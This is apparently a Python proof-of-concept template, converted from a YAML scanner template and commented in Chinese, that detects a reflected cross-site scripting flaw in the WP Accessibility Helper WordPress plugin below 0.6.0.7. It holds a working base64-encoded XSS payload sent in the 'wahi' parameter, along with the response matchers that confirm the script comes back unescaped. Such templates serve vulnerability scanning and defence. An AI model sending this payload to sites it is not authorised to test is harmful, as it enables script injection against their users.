# -*- coding: utf-8 -*-
# POC: WP Accessibility Helper (WAH) < 0.6.0.7 - Reflected Cross-Site Scripting (XSS)  [severity: medium]
# 源文件: accessibility-helper-xss-19.yaml  (由 poc2py.py 从 YAML 精确转换, 1:1 镜像)
# Python 脚本 POC: vuln5.py 加载器 exec 后提取模块级 POC 字典, 语义与 YAML 完全一致
# 5 要素: info(名称/等级) / http[].method|path(目标) / payloads(载荷) /
#          http[].matchers(状态码/返回信息) / extractors(指纹提取)
POC = {'id': 'accessibility-helper-xss',
 'info': {'name': 'WP Accessibility Helper (WAH) < 0.6.0.7 - Reflected Cross-Site Scripting (XSS)',
          'author': 'dhiyaneshDK',
          'severity': 'medium',
          'description': 'The plugin does not sanitise and escape the wahi parameter before '
                         'outputting back its base64 decode value in the page, leading to a '
                         'Reflected Cross-Site Scripting issue.',
          'reference': ['https://wpscan.com/vulnerability/7142a538-7c3d-4dd0-bd2c-cbd2efaf53c5'],
          'tags': 'xss,wordpress,wp-plugin,wp'},
 'requests': [{'method': 'GET',
               'path': ['{{BaseURL}}/?wahi=JzthbGVydChkb2N1bWVudC5kb21haW4pOy8v'],
               'matchers-condition': 'and',
               'matchers': [{'type': 'word',
                             'part': 'body',
                             'words': ["var wah_target_src = '';alert(document.domain);//';"]},
                            {'type': 'word', 'part': 'header', 'words': ['text/html']},
                            {'type': 'status', 'status': [200]}]}]}
